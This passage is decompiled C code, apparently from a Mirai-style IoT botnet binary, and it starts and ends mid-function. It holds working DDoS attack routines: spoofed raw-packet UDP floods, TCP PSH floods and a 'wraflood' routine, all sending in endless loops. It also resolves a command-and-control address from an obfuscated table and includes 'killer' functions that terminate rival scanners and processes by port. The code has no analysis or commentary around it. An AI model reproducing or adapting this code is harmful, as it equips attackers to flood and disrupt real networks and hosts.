        *(undefined1 **)((int)pvVar2 + local_2c * 4) = puVar5;
        *puVar5 = 0x45;
        puVar5[1] = (char)local_34;
        *(short *)(puVar5 + 2) = (short)local_40 + 0x20;
        if (local_38 != 0) {
          *(undefined2 *)(puVar5 + 6) = 0x4000;
        }
        *(short *)(puVar5 + 0x14) = sVar7;
        puVar5[9] = 0x11;
        uVar11 = *(undefined4 *)puVar1;
        *(short *)(puVar5 + 0x18) = (short)local_40 + 0xc;
        *(short *)(puVar5 + 0x16) = sVar8;
        *(undefined4 *)(puVar5 + 0xc) = uVar11;
        *(undefined4 *)(puVar5 + 0x10) = *(undefined4 *)(local_2c * 0x18 + param_2 + 0x10);
        *(undefined4 *)(puVar5 + 0x1c) = 0xffffffff;
        util_memcpy(puVar5 + 0x20,local_30);
      }
      do {
        for (local_3c = 0; local_3c < (int)param_1; local_3c = local_3c + 1) {
          __buf = *(void **)((int)pvVar2 + local_3c * 4);
          local_38 = (int)__buf + 0x14;
          iVar4 = local_3c * 0x18 + param_2;
          if (*(byte *)(iVar4 + 0x14) < 0x20) {
            local_38 = *(int *)(iVar4 + 0x10);
            uVar3 = rand_next();
            *(uint *)((int)__buf + 0x10) =
                 (uVar3 >> (*(byte *)(local_3c * 0x18 + param_2 + 0x14) & 0x1f)) + local_38;
          }
          if (sVar6 == -1) {
            uVar9 = rand_next();
            *(undefined2 *)((int)__buf + 4) = uVar9;
          }
          if (sVar7 == -1) {
            uVar9 = rand_next();
            *(undefined2 *)((int)__buf + 0x14) = uVar9;
          }
          if (sVar8 == -1) {
            uVar9 = rand_next();
            *(undefined2 *)((int)__buf + 0x16) = uVar9;
          }
          *(undefined2 *)((int)__buf + 10) = 0;
          uVar9 = checksum_generic(__buf,0x14);
          *(undefined2 *)((int)__buf + 10) = uVar9;
          *(undefined2 *)((int)__buf + 0x1a) = 0;
          uVar9 = checksum_tcpudp(__buf,(int)__buf + 0x14,*(undefined2 *)((int)__buf + 0x18),
                                  local_40 + 0xc);
          *(undefined2 *)((int)__buf + 0x1a) = uVar9;
          __addr = (sockaddr *)(local_3c * 0x18 + param_2);
          *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)__buf + 0x16);
          sendto(__fd,__buf,local_40 + 0x20,0x4000,__addr,0x10);
        }
      } while( true );
    }
    close(__fd);
  }
  return;
}

// ---- attack_udp_plain @ 004049dc ----

void attack_udp_plain(size_t param_1,sockaddr *param_2,undefined4 param_3,undefined4 param_4)

{
  char cVar1;
  void *pvVar2;
  void *pvVar3;
  short sVar4;
  sa_family_t sVar5;
  short sVar6;
  int __fd;
  uint uVar7;
  int iVar8;
  void *pvVar9;
  int iVar10;
  sockaddr local_48;
  uint local_38;
  undefined4 local_34;
  sockaddr *local_30;
  
  pvVar2 = calloc(param_1,4);
  pvVar3 = calloc(param_1,4);
  sVar4 = attack_get_opt_int(param_3,param_4,7,0xffff);
  sVar5 = attack_get_opt_int(param_3,param_4,6,0xffff);
  local_38 = attack_get_opt_int(param_3,param_4,0,0x1000);
  local_34 = attack_get_opt_int(param_3,param_4,1,1);
  local_48.sa_family = 0;
  local_48.sa_data[0] = '\0';
  local_48.sa_data[1] = '\0';
  local_48.sa_data[2] = '\0';
  local_48.sa_data[3] = '\0';
  local_48.sa_data[4] = '\0';
  local_48.sa_data[5] = '\0';
  local_48.sa_data[6] = '\0';
  local_48.sa_data[7] = '\0';
  local_48.sa_data[8] = '\0';
  local_48.sa_data[9] = '\0';
  local_48.sa_data[10] = '\0';
  local_48.sa_data[0xb] = '\0';
  local_48.sa_data[0xc] = '\0';
  local_48.sa_data[0xd] = '\0';
  if (sVar5 == 0xffff) {
    sVar5 = rand_next();
  }
  local_30 = &local_48;
  iVar8 = 0;
  while( true ) {
    if ((int)param_1 <= iVar8) {
      cVar1 = (char)local_34;
      uVar7 = local_38 & 0xffff;
      do {
        for (iVar8 = 0; iVar8 != param_1 << 2; iVar8 = iVar8 + 4) {
          pvVar9 = *(void **)((int)pvVar2 + iVar8);
          if (cVar1 != '\0') {
            rand_str(pvVar9,uVar7);
          }
          send(*(int *)((int)pvVar3 + iVar8),pvVar9,uVar7,0x4000);
        }
      } while( true );
    }
    pvVar9 = calloc(0xffff,1);
    *(void **)((int)pvVar2 + iVar8 * 4) = pvVar9;
    sVar6 = sVar4;
    if (sVar4 == -1) {
      sVar6 = rand_next();
    }
    *(short *)param_2->sa_data = sVar6;
    __fd = socket(2,1,0x11);
    *(int *)((int)pvVar3 + iVar8 * 4) = __fd;
    if (__fd == -1) break;
    local_48.sa_family = 2;
    local_48.sa_data._0_2_ = sVar5;
    local_48.sa_data[2] = '\0';
    local_48.sa_data[3] = '\0';
    local_48.sa_data[4] = '\0';
    local_48.sa_data[5] = '\0';
    bind(__fd,local_30,0x10);
    if ((byte)param_2[1].sa_data[2] < 0x20) {
      iVar10 = *(int *)(param_2 + 1);
      uVar7 = rand_next();
      *(uint *)(param_2->sa_data + 2) = (uVar7 >> ((byte)param_2[1].sa_data[2] & 0x1f)) + iVar10;
    }
    connect(__fd,param_2,0x10);
    iVar8 = iVar8 + 1;
    param_2 = (sockaddr *)(param_2[1].sa_data + 6);
  }
  return;
}

// ---- attack_wraflood @ 00404c88 ----
void attack_wraflood(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  undefined *puVar1;
  uint uVar2;
  short sVar8;
  uint uVar3;
  uint uVar4;
  short sVar9;
  int __fd;
  int iVar5;
  undefined2 uVar10;
  undefined4 uVar6;
  sockaddr *__addr;
  undefined1 *puVar7;
  void *__buf;
  undefined4 auStack_d0 [11];
  undefined4 auStack_a4 [9];
  undefined1 auStack_80 [3];
  undefined1 local_7d;
  char local_79;
  char local_74;
  char local_73;
  char local_72;
  char local_71;
  int local_64;
  uint local_60;
  void *local_5c;
  undefined4 local_58;
  int local_54;
  int local_50;
  uint local_4c;
  undefined1 *local_48;
  uint local_44;
  uint local_40;
  uint local_3c;
  undefined4 local_38;
  uint local_34;
  int local_30;
  
  rand_init();
  local_5c = calloc(param_1,4);
  uVar2 = attack_get_opt_int(param_3,param_4,2,0);
  sVar8 = attack_get_opt_int(param_3,param_4,3,0xffff);
  uVar3 = attack_get_opt_int(param_3,param_4,4,0x40);
  local_58 = attack_get_opt_int(param_3,param_4,5,0);
  uVar4 = attack_get_opt_int(param_3,param_4,6,0xffff);
  sVar9 = attack_get_opt_int(param_3,param_4,7,0xffff);
  local_60 = attack_get_opt_int(param_3,param_4,0x11,0xffff);
  local_50 = attack_get_opt_int(param_3,param_4,0x12,0);
  local_4c = attack_get_opt_int(param_3,param_4,0xb,0);
  local_48 = (undefined1 *)attack_get_opt_int(param_3,param_4,0xc,0);
  local_44 = attack_get_opt_int(param_3,param_4,0xd,0);
  local_40 = attack_get_opt_int(param_3,param_4,0xe,0);
  local_3c = attack_get_opt_int(param_3,param_4,0xf,1);
  local_38 = attack_get_opt_int(param_3,param_4,0x10,0);
  attack_get_opt_int(param_3,param_4,1,0);
  local_54 = attack_get_opt_ip(param_3,param_4,0x19,*(undefined4 *)PTR_LOCAL_ADDR_004a4cb0);
  __fd = socket(2,3,6);
  if (__fd != -1) {
    local_64 = 1;
    iVar5 = setsockopt(__fd,0,3,&local_64,4);
    if (iVar5 != -1) {
      local_34 = uVar2 & 0xff;
      local_30 = (int)(char)local_58;
      uVar3 = uVar3 & 0xff;
      local_58 = uVar4 & 0xffff;
      local_4c = ((uint)local_48 & 1) << 4 | (local_4c & 1) << 5;
      for (local_64 = 0; local_64 < (int)param_1; local_64 = local_64 + 1) {
        iVar5 = local_64 * 4;
        puVar7 = (undefined1 *)calloc(0x5e6,1);
        *(short *)(puVar7 + 4) = sVar8;
        *puVar7 = 0x45;
        *(undefined1 **)((int)local_5c + iVar5) = puVar7;
        puVar7[1] = (char)local_34;
        *(undefined2 *)(puVar7 + 2) = 0x40;
        *(undefined2 *)(puVar7 + 6) = 0x4000;
        if (uVar3 == 0) {
          uVar2 = rand_next();
          uVar3 = uVar2 % 0x1f + 100;
        }
        puVar7[8] = (char)uVar3;
        if (local_30 != 0) {
          *(undefined2 *)(puVar7 + 6) = 0x4000;
        }
        puVar1 = PTR_LAB_004a4c50;
        puVar7[9] = 6;
        *(short *)(puVar7 + 0x16) = sVar9;
        *(int *)(puVar7 + 0xc) = local_54;
        *(undefined4 *)(puVar7 + 0x10) = *(undefined4 *)(local_64 * 0x18 + param_2 + 0x10);
        *(short *)(puVar7 + 0x14) = (short)local_58;
        *(uint *)(puVar7 + 0x18) = local_60 & 0xffff;
        puVar7[0x21] = (byte)local_4c | (byte)((local_44 & 1) << 3) | (byte)((local_40 & 1) << 2) |
                       (byte)((local_3c & 1) << 1) | (byte)local_38 & 1 | puVar7[0x21] & 0xc0;
        memcpy(auStack_d0,puVar1 + 0x4e6c,0x2c);
        local_48 = auStack_80;
        memcpy(local_48,PTR_LAB_004a4c50 + 0x4e98,0x19);
        memcpy(auStack_a4,PTR_LAB_004a4c50 + 0x4eb4,0x24);
        uVar2 = rand_next();
        local_7d = (undefined1)auStack_a4[uVar2 % 9];
        uVar2 = rand_next();
        local_79 = (char)(uVar2 % 6) + '\x06';
        uVar2 = rand_next();
        local_74 = (char)(uVar2 % 0xfa) + '\x01';
        uVar2 = rand_next();
        local_73 = (char)(uVar2 % 0xfa) + '\x01';
        uVar2 = rand_next();
        local_72 = (char)(uVar2 % 0xfa) + '\x01';
        uVar2 = rand_next();
        local_71 = (char)(uVar2 % 0xfa) + '\x01';
        uVar2 = rand_next();
        *(short *)(puVar7 + 0x22) = (short)auStack_d0[uVar2 % 0xb];
        memcpy(puVar7 + 0x28,local_48,0x18);
        *(ushort *)(puVar7 + 0x20) = *(ushort *)(puVar7 + 0x20) & 0xfff | 0xb000;
      }
      do {
        for (local_64 = 0; local_64 < (int)param_1; local_64 = local_64 + 1) {
          __buf = *(void **)((int)local_5c + local_64 * 4);
          iVar5 = local_64 * 0x18 + param_2;
          if (*(byte *)(iVar5 + 0x14) < 0x20) {
            local_4c = *(uint *)(iVar5 + 0x10);
            uVar2 = rand_next();
            *(uint *)((int)__buf + 0x10) =
                 (uVar2 >> (*(byte *)(local_64 * 0x18 + param_2 + 0x14) & 0x1f)) + local_4c;
          }
          if (local_54 == -1) {
            local_4c = rand_next();
            uVar2 = rand_next();
            local_4c = local_4c & 0xff000000 | uVar2 & 0xff0000;
            uVar2 = rand_next();
            local_4c = uVar2 & 0xff00 | local_4c;
            uVar2 = rand_next();
            *(uint *)((int)__buf + 0xc) = uVar2 & 0xff | local_4c;
          }
          if (sVar8 == -1) {
            uVar10 = rand_next();
            *(undefined2 *)((int)__buf + 4) = uVar10;
          }
          if (local_58 == 0xffff) {
            uVar10 = rand_next();
            *(undefined2 *)((int)__buf + 0x14) = uVar10;
          }
          if (sVar9 == -1) {
            uVar10 = rand_next();
            *(undefined2 *)((int)__buf + 0x16) = uVar10;
          }
          if (local_60 == 0xffff) {
            uVar6 = rand_next();
            *(undefined4 *)((int)__buf + 0x18) = uVar6;
          }
          if (local_50 == 0xffff) {
            uVar6 = rand_next();
            *(undefined4 *)((int)__buf + 0x1c) = uVar6;
          }
          *(undefined2 *)((int)__buf + 10) = 0;
          uVar10 = checksum_generic(__buf,0x14);
          *(undefined2 *)((int)__buf + 10) = uVar10;
          *(undefined2 *)((int)__buf + 0x24) = 0;
          uVar10 = checksum_tcpudp(__buf,(int)__buf + 0x14,0x2c,0x2c);
          *(undefined2 *)((int)__buf + 0x24) = uVar10;
          __addr = (sockaddr *)(local_64 * 0x18 + param_2);
          *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)__buf + 0x16);
          sendto(__fd,__buf,0x40,0x4000,__addr,0x10);
        }
      } while( true );
    }
    close(__fd);
  }
  return;
}

// ---- attack_tcppsh @ 004054a0 ----
void attack_tcppsh(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  short sVar1;
  undefined1 uVar11;
  short sVar8;
  short sVar9;
  int iVar2;
  int iVar3;
  int __fd;
  int iVar4;
  uint uVar5;
  undefined4 uVar6;
  undefined2 uVar10;
  sockaddr *__addr;
  undefined1 *puVar7;
  void *__buf;
  int local_68 [2];
  uint local_60;
  void *local_5c;
  uint local_58;
  undefined4 local_54;
  undefined4 local_50;
  int local_4c;
  uint local_48;
  uint local_44;
  uint local_40;
  uint local_3c;
  uint local_38;
  undefined4 local_34;
  undefined4 local_30;
  undefined1 *local_2c;
  
  local_5c = calloc(param_1,4);
  uVar11 = attack_get_opt_int(param_3,param_4,2,0);
  sVar8 = attack_get_opt_int(param_3,param_4,3,0xffff);
  local_58 = attack_get_opt_int(param_3,param_4,4,0x40);
  local_54 = attack_get_opt_int(param_3,param_4,5,0);
  local_50 = attack_get_opt_int(param_3,param_4,6,0xffff);
  sVar9 = attack_get_opt_int(param_3,param_4,7,0xffff);
  local_60 = attack_get_opt_int(param_3,param_4,0x11,0xffff);
  local_4c = attack_get_opt_int(param_3,param_4,0x12,0xffff);
  local_48 = attack_get_opt_int(param_3,param_4,0xb,0);
  local_44 = attack_get_opt_int(param_3,param_4,0xc,1);
  local_40 = attack_get_opt_int(param_3,param_4,0xd,1);
  local_3c = attack_get_opt_int(param_3,param_4,0xe,0);
  local_38 = attack_get_opt_int(param_3,param_4,0xf,0);
  local_34 = attack_get_opt_int(param_3,param_4,0x10,0);
  iVar2 = attack_get_opt_int(param_3,param_4,0,0x5b2);
  local_30 = attack_get_opt_int(param_3,param_4,1,1);
  iVar3 = attack_get_opt_ip(param_3,param_4,0x19,*(undefined4 *)PTR_LOCAL_ADDR_004a4cb0);
  __fd = socket(2,3,6);
  if (__fd != -1) {
    local_68[0] = 1;
    iVar4 = setsockopt(__fd,0,3,local_68,4);
    if (iVar4 != -1) {
      local_58 = local_58 & 0xff;
      sVar1 = local_50._2_2_;
      local_68[0] = 0;
      local_54 = (int)(char)local_54;
      local_50 = iVar2 + 0x28;
      local_48 = (local_48 & 1) << 5 | 0xffffa000;
      while (local_68[0] < (int)param_1) {
        local_2c = (undefined1 *)local_68[0];
        puVar7 = (undefined1 *)calloc(0x5b2,1);
        puVar7[1] = uVar11;
        *(short *)(puVar7 + 4) = sVar8;
        *(undefined1 **)((int)local_5c + (int)local_2c * 4) = puVar7;
        *puVar7 = 0x45;
        *(short *)(puVar7 + 2) = (short)local_50;
        puVar7[8] = (char)local_58;
        if (local_54 != 0) {
          *(undefined2 *)(puVar7 + 6) = 0x4000;
        }
        *(int *)(puVar7 + 0xc) = iVar3;
        puVar7[9] = 6;
        *(short *)(puVar7 + 0x14) = sVar1;
        *(short *)(puVar7 + 0x16) = sVar9;
        *(undefined4 *)(puVar7 + 0x10) = *(undefined4 *)((int)local_2c * 0x18 + param_2 + 0x10);
        *(uint *)(puVar7 + 0x18) = local_60 & 0xffff;
        *(ushort *)(puVar7 + 0x20) =
             (ushort)local_48 | (ushort)((local_44 & 1) << 4) | (ushort)((local_40 & 1) << 3) |
             (ushort)((local_3c & 1) << 2) | (ushort)((local_38 & 1) << 1) | (ushort)local_34 & 1 |
             *(ushort *)(puVar7 + 0x20) & 0xfc0;
        local_2c = puVar7;
        iVar4 = rand();
        local_68[0] = local_68[0] + 1;
        *(short *)(local_2c + 0x22) = (short)(iVar4 % 0xffff);
      }
      local_54 = (int)(char)local_30;
      local_58 = iVar2 + 0x14;
      local_50 = local_58 & 0xffff;
      local_48 = iVar2 + 0x28;
      do {
        for (local_68[0] = 0; local_68[0] < (int)param_1; local_68[0] = local_68[0] + 1) {
          __buf = *(void **)((int)local_5c + local_68[0] * 4);
          local_44 = (int)__buf + 0x14;
          iVar4 = local_68[0] * 0x18 + param_2;
          if (*(byte *)(iVar4 + 0x14) < 0x20) {
            local_44 = *(int *)(iVar4 + 0x10);
            uVar5 = rand_next();
            *(uint *)((int)__buf + 0x10) =
                 (uVar5 >> (*(byte *)(local_68[0] * 0x18 + param_2 + 0x14) & 0x1f)) + local_44;
          }
          if (iVar3 == -1) {
            uVar6 = rand_next();
            *(undefined4 *)((int)__buf + 0xc) = uVar6;
          }
          if (sVar8 == -1) {
            uVar10 = rand_next();
            *(undefined2 *)((int)__buf + 4) = uVar10;
          }
          if (sVar1 == -1) {
            uVar10 = rand_next();
            *(undefined2 *)((int)__buf + 0x14) = uVar10;
          }
          if (sVar9 == -1) {
            uVar10 = rand_next();
            *(undefined2 *)((int)__buf + 0x16) = uVar10;
          }
          if (local_60 == 0xffff) {
            uVar6 = rand_next();
            *(undefined4 *)((int)__buf + 0x18) = uVar6;
          }
          if (local_4c == 0xffff) {
            uVar6 = rand_next();
            *(undefined4 *)((int)__buf + 0x1c) = uVar6;
          }
          if (local_54 != 0) {
            rand_str((int)__buf + 0x28,iVar2);
          }
          *(undefined2 *)((int)__buf + 10) = 0;
          uVar10 = checksum_generic(__buf,0x14);
          *(undefined2 *)((int)__buf + 10) = uVar10;
          *(undefined2 *)((int)__buf + 0x24) = 0;
          uVar10 = checksum_tcpudp(__buf,(int)__buf + 0x14,local_50,local_58);
          *(undefined2 *)((int)__buf + 0x24) = uVar10;
          __addr = (sockaddr *)(local_68[0] * 0x18 + param_2);
          *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)__buf + 0x16);
          sendto(__fd,__buf,local_48,0x4000,__addr,0x10);
        }
      } while( true );
    }
    close(__fd);
  }
  return;
}

// ---- attack_udp_custom @ 00405b38 ----
void attack_udp_custom(size_t param_1,sockaddr *param_2,undefined4 param_3,undefined4 param_4)

{
  int *piVar1;
  undefined4 *puVar2;
  int *piVar3;
  short sVar8;
  sa_family_t sVar9;
  uint uVar4;
  ushort uVar10;
  char *__s;
  uint uVar5;
  size_t sVar6;
  void *pvVar7;
  short sVar11;
  size_t sVar12;
  int *piVar13;
  uint uVar14;
  undefined4 *puVar15;
  int iVar16;
  char *__buf;
  int iVar17;
  sockaddr local_50;
  uint local_40;
  undefined4 *local_3c;
  sockaddr *local_38;
  undefined4 local_34;
  int local_30;
  
  local_3c = (undefined4 *)calloc(param_1,4);
  piVar3 = (int *)calloc(param_1,4);
  sVar8 = attack_get_opt_int(param_3,param_4,7,0xffff);
  sVar9 = attack_get_opt_int(param_3,param_4,6,0xffff);
  local_38 = (sockaddr *)attack_get_opt_int(param_3,param_4,0,0x200);
  uVar4 = attack_get_opt_int(param_3,param_4,0x1b,1);
  uVar10 = attack_get_opt_int(param_3,param_4,0x1c,1);
  local_34 = attack_get_opt_int(param_3,param_4,1,1);
  local_50.sa_family = 0;
  local_50.sa_data[0] = '\0';
  local_50.sa_data[1] = '\0';
  local_50.sa_data[2] = '\0';
  local_50.sa_data[3] = '\0';
  local_50.sa_data[4] = '\0';
  local_50.sa_data[5] = '\0';
  local_50.sa_data[6] = '\0';
  local_50.sa_data[7] = '\0';
  local_50.sa_data[8] = '\0';
  local_50.sa_data[9] = '\0';
  local_50.sa_data[10] = '\0';
  local_50.sa_data[0xb] = '\0';
  local_50.sa_data[0xc] = '\0';
  local_50.sa_data[0xd] = '\0';
  __s = (char *)attack_get_opt_str(param_3,param_4,0x1d,0);
  local_40 = attack_get_opt_int(param_3,param_4,0x1e,0);
  if (sVar9 == 0xffff) {
    uVar5 = rand_next();
    sVar9 = (short)(uVar5 % 0xfbff) + 0x400;
  }
  if (__s == (char *)0x0) {
    if (((uVar4 & 0xffff) == 1) && (uVar10 == 1)) {
      sVar12 = (uint)local_38 & 0xffff;
    }
    else {
      uVar14 = (uint)uVar10 - (uVar4 & 0xffff);
      uVar5 = rand_next();
      if (uVar14 == 0) {
        trap(7);
      }
      sVar12 = (uVar4 & 0xffff) + uVar5 % uVar14 & 0xffff;
    }
  }
  else {
    sVar12 = strlen(__s);
    sVar12 = sVar12 & 0xffff;
  }
  local_38 = &local_50;
  for (iVar16 = 0; iVar16 < (int)param_1; iVar16 = iVar16 + 1) {
    pvVar7 = calloc(0xffff,1);
    local_3c[iVar16] = pvVar7;
    sVar11 = sVar8;
    if (sVar8 == -1) {
      uVar4 = rand_next();
      sVar11 = (short)(uVar4 % 0xd8ef) + 10000;
    }
    *(short *)param_2->sa_data = sVar11;
    local_30 = socket(2,1,0x11);
    piVar3[iVar16] = local_30;
    if (local_30 == -1) {
      return;
    }
    local_50.sa_family = 2;
    local_50.sa_data._0_2_ = sVar9;
    local_50.sa_data[2] = '\0';
    local_50.sa_data[3] = '\0';
    local_50.sa_data[4] = '\0';
    local_50.sa_data[5] = '\0';
    bind(local_30,local_38,0x10);
    if ((byte)param_2[1].sa_data[2] < 0x20) {
      iVar17 = *(int *)(param_2 + 1);
      uVar4 = rand_next();
      *(uint *)(param_2->sa_data + 2) = (uVar4 >> ((byte)param_2[1].sa_data[2] & 0x1f)) + iVar17;
    }
    connect(local_30,param_2,0x10);
    param_2 = (sockaddr *)(param_2[1].sa_data + 6);
  }
  local_38 = (sockaddr *)(int)(char)local_34;
  uVar5 = local_40 & 0xff;
  uVar4 = local_40 & 0xff;
  piVar1 = piVar3;
  puVar2 = local_3c;
  do {
    do {
      puVar15 = puVar2;
      piVar13 = piVar1;
      piVar1 = piVar3;
      puVar2 = local_3c;
    } while (piVar13 == piVar3 + param_1);
    if (__s == (char *)0x0) {
      __buf = (char *)*puVar15;
      if (local_38 != (sockaddr *)0x0) {
        rand_str(__buf,sVar12);
      }
      if (uVar5 == 0) goto LAB_00405f20;
      sVar6 = 0;
      while ((int)sVar6 < (int)uVar4) {
        local_40 = sVar6;
        send(*piVar13,__buf,sVar12,0x4000);
        sVar6 = local_40 + 1;
      }
    }
    else {
      sVar6 = strlen(__s);
      sVar12 = sVar6 & 0xffff;
      __buf = __s;
      if (uVar5 == 0) {
LAB_00405f20:
        send(*piVar13,__buf,sVar12,0x4000);
      }
      else {
        uVar14 = sVar6 & 0xffff;
        for (iVar16 = 0; iVar16 < (int)uVar4; iVar16 = iVar16 + 1) {
          local_40 = uVar14;
          send(*piVar13,__s,uVar14,0x4000);
          uVar14 = local_40;
        }
      }
    }
    piVar1 = piVar13 + 1;
    puVar2 = puVar15 + 1;
  } while( true );
}

// ---- huawei_kill @ 00405fb8 ----

void huawei_kill(void)

{
  kill(*(__pid_t *)PTR_huawei_scanner_pid_004a4df8,9);
  return;
}

// ---- teardown_connection @ 00406018 ----

void teardown_connection(void)

{
  undefined *puVar1;
  
  puVar1 = PTR_fd_serv_004a4c70;
  if (*(int *)PTR_fd_serv_004a4c70 != -1) {
    close(*(int *)PTR_fd_serv_004a4c70);
  }
  *(undefined4 *)puVar1 = 0xffffffff;
  sleep(1);
  return;
}

// ---- resolve_cnc_addr @ 00406078 ----

void resolve_cnc_addr(void)

{
  undefined *puVar1;
  char *__cp;
  int iVar2;
  byte *pbVar3;
  uint uVar4;
  in_addr local_18 [3];
  
  table_unlock_val(1);
  __cp = (char *)table_retrieve_val(1,0);
  iVar2 = inet_aton(__cp,local_18);
  puVar1 = PTR_srv_addr_004a4c88;
  if (iVar2 == 0) {
    pbVar3 = (byte *)resolv_lookup(__cp);
    table_lock_val(1);
    if (pbVar3 != (byte *)0x0) {
      iVar2 = *(int *)(pbVar3 + 4);
      uVar4 = rand_next();
      puVar1 = PTR_srv_addr_004a4c88;
      if (*pbVar3 == 0) {
        trap(7);
      }
      *(undefined4 *)(PTR_srv_addr_004a4c88 + 4) =
           *(undefined4 *)(iVar2 + (uVar4 % (uint)*pbVar3) * 4);
      resolv_entries_free(pbVar3);
      *(undefined2 *)(puVar1 + 2) = 0xe22b;
    }
  }
  else {
    *(in_addr_t *)(PTR_srv_addr_004a4c88 + 4) = local_18[0].s_addr;
    *(undefined2 *)(puVar1 + 2) = 0xe22b;
    table_lock_val(1);
  }
  return;
}

// ---- nvr_scanner_kill @ 0040678c ----

void nvr_scanner_kill(void)

{
  kill(*(__pid_t *)PTR_nvr_scanner_pid_004a4dfc,9);
  return;
}

// ---- killer_kill_by_port @ 004072a8 ----

bool killer_kill_by_port(undefined4 param_1)

{
  byte bVar1;
  bool bVar2;
  int iVar3;
  int iVar4;
  undefined4 uVar5;
  int iVar6;
  byte *pbVar7;
  char *pcVar8;
  DIR *__dirp;
  dirent64 *pdVar9;
  ssize_t sVar10;
  DIR *__dirp_00;
  __pid_t __pid;
  bool bVar11;
  int iVar12;
  char acStack_2260 [4096];
  char acStack_1260 [4096];
  byte local_260 [516];
  undefined2 local_5c;
  undefined2 local_5a;
  undefined1 local_58;
  undefined4 local_4c;
  undefined4 local_48;
  undefined4 local_44;
  undefined4 local_40;
  byte *local_38;
  undefined *local_34;
  int local_30;
  
  memset(acStack_1260,0,0x1000);
  memset(acStack_2260,0,0x1000);
  memset(local_260,0,0x201);
  local_4c = 0;
  local_48 = 0;
  local_44 = 0;
  local_40 = 0;
  util_itoa(param_1,0x10,&local_5c);
  iVar3 = util_strlen(&local_5c);
  if (iVar3 == 2) {
    local_58 = 0;
    local_5a = local_5c;
    local_5c = 0x3030;
  }
  table_unlock_val(0xc);
  table_unlock_val(0xd);
  table_unlock_val(0xe);
  iVar3 = open64(PTR_LAB_004a4c50 + 0x4fe8,0);
  if (iVar3 != -1) {
LAB_004073f8:
    do {
      do {
        do {
          iVar4 = util_fdgets(local_260,0x200,iVar3);
          if (iVar4 == 0) goto LAB_00407574;
          iVar4 = 0;
          do {
            iVar6 = iVar4;
            bVar1 = local_260[iVar6];
            if (bVar1 == 0) goto LAB_004073f8;
            iVar4 = iVar6 + 1;
          } while (bVar1 != 0x3a);
          iVar4 = iVar6 + 2;
          do {
            iVar12 = iVar4;
            iVar4 = iVar12 + 1;
          } while ((local_260[iVar12] & 0xdf) != 0);
          local_260[iVar12] = 0;
          local_38 = local_260 + iVar6 + 2;
          uVar5 = util_strlen();
          iVar6 = util_stristr(local_38,uVar5,&local_5c);
        } while (iVar6 == -1);
        pbVar7 = local_260 + iVar4;
        bVar2 = false;
        bVar11 = false;
        iVar6 = 0;
        while( true ) {
          bVar1 = pbVar7[1];
          iVar4 = iVar4 + 1;
          if (bVar1 == 0) break;
          if ((bVar1 == 0x20) || (bVar1 == 9)) {
            pbVar7 = pbVar7 + 1;
            bVar11 = true;
          }
          else if (bVar11) {
            iVar6 = iVar6 + 1;
            if (iVar6 == 1) {
              bVar2 = (bool)(bVar2 | pbVar7[2] == 0x41);
            }
            else if (iVar6 == 7) break;
            pbVar7 = pbVar7 + 1;
            bVar11 = false;
          }
          else {
            pbVar7 = pbVar7 + 1;
          }
        }
        iVar6 = iVar4;
      } while (!bVar2);
      for (; (local_260[iVar6] & 0xdf) != 0; iVar6 = iVar6 + 1) {
      }
      pbVar7 = local_260 + iVar4;
      local_260[iVar6] = 0;
      iVar4 = util_strlen(pbVar7);
    } while (0xf < iVar4);
    util_strcpy(&local_4c,pbVar7);
LAB_00407574:
    close(iVar3);
    local_38 = (byte *)&local_4c;
    iVar3 = util_strlen(local_38);
    if (iVar3 != 0) {
      bVar2 = false;
      pcVar8 = (char *)table_retrieve_val(0xc,0);
      __dirp = opendir(pcVar8);
      if (__dirp != (DIR *)0x0) {
        local_34 = PTR_translit_to_tbl_2648__004a4d10 + -0x7900;
        while ((pdVar9 = readdir64(__dirp), pdVar9 != (dirent64 *)0x0 && (!bVar2))) {
          if ((byte)(pdVar9->d_name[0] - 0x30U) < 10) {
            pcVar8 = pdVar9->d_name;
            uVar5 = table_retrieve_val(0xc,0);
            util_strcpy(acStack_1260,uVar5);
            iVar3 = util_strlen(acStack_1260);
            util_strcpy(acStack_1260 + iVar3,pcVar8);
            iVar3 = util_strlen(acStack_1260);
            uVar5 = table_retrieve_val(0xd,0);
            util_strcpy(acStack_1260 + iVar3,uVar5);
            sVar10 = readlink(acStack_1260,acStack_2260,0x1000);
            if (sVar10 != -1) {
              uVar5 = table_retrieve_val(0xc,0);
              util_strcpy(acStack_1260,uVar5);
              iVar3 = util_strlen(acStack_1260);
              util_strcpy(acStack_1260 + iVar3,pcVar8);
              iVar3 = util_strlen(acStack_1260);
              uVar5 = table_retrieve_val(0xe,0);
              util_strcpy(acStack_1260 + iVar3,uVar5);
              __dirp_00 = opendir(acStack_1260);
              if (__dirp_00 != (DIR *)0x0) {
                while ((pdVar9 = readdir64(__dirp_00), pdVar9 != (dirent64 *)0x0 && (!bVar2))) {
                  util_zero(acStack_2260,0x1000);
                  uVar5 = table_retrieve_val(0xc,0);
                  util_strcpy(acStack_1260,uVar5);
                  iVar3 = util_strlen(acStack_1260);
                  util_strcpy(acStack_1260 + iVar3,pcVar8);
                  local_30 = util_strlen(acStack_1260);
                  uVar5 = table_retrieve_val(0xe,0);
                  util_strcpy(acStack_1260 + local_30,uVar5);
                  iVar3 = util_strlen(acStack_1260);
                  util_strcpy(acStack_1260 + iVar3,local_34);
                  iVar3 = util_strlen(acStack_1260);
                  util_strcpy(acStack_1260 + iVar3,pdVar9->d_name);
                  sVar10 = readlink(acStack_1260,acStack_2260,0x1000);
                  if (sVar10 != -1) {
                    uVar5 = util_strlen(acStack_2260);
                    iVar3 = util_stristr(acStack_2260,uVar5,local_38);
                    if (iVar3 != -1) {
                      bVar2 = true;
                      __pid = util_atoi(pcVar8,10);
                      kill(__pid,9);
                    }
                  }
                }
                closedir(__dirp_00);
              }
            }
          }
        }
        closedir(__dirp);
      }
      sleep(1);
      table_lock_val(0xc);
      table_lock_val(0xd);
      table_lock_val(0xe);
      return bVar2;
    }
    table_lock_val(0xc);
    table_lock_val(0xd);
    table_lock_val(0xe);
  }
  return false;
}

// ---- kill @ 00408a5c ----

int kill(__pid_t __pid,int __sig)

{
  int iVar1;
  int in_a3;
  
  syscall(0);
  if (in_a3 == 0) {
    return 0xfc5;
  }
  iVar1 = (*(code *)PTR___syscall_error_004a4ee8)();
  return iVar1;
}

// ---- __isoc23_strtol @ 00409b4c ----

void __isoc23_strtol(void)

{
